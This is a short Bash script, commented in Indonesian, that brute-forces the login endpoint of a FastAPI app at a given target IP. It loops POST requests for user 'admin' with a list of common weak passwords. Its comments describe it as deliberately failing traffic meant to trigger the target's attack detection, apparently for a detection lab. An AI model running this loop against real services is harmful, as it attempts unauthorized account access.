#!/bin/bash
# Dijalankan DI ATTACKER. Brute force LOGIN aplikasi (bukan SSH) ke FastAPI target.
# Banyak percobaan login gagal beruntun -> target menandainya attack di application log.
# Tidak memakai kredensial benar. Pemakaian: session_appbrute.sh <ip_target> <durasi_detik>
set -euo pipefail

TARGET="${1:?ip privat target}"
DURATION="${2:-120}"
BASE="http://${TARGET}:8080"
WORDS=(admin root password 123456 test qwerty letmein welcome pass123 guest)
END=$(( $(date +%s) + DURATION ))

n=0
while [ "$(date +%s)" -lt "$END" ]; do
  w=${WORDS[$((RANDOM % ${#WORDS[@]}))]}
  curl -s -o /dev/null -X POST "$BASE/login" -d "username=admin&password=$w" && n=$((n+1))
done
echo "sesi APP BRUTE selesai, percobaan login gagal=$n"
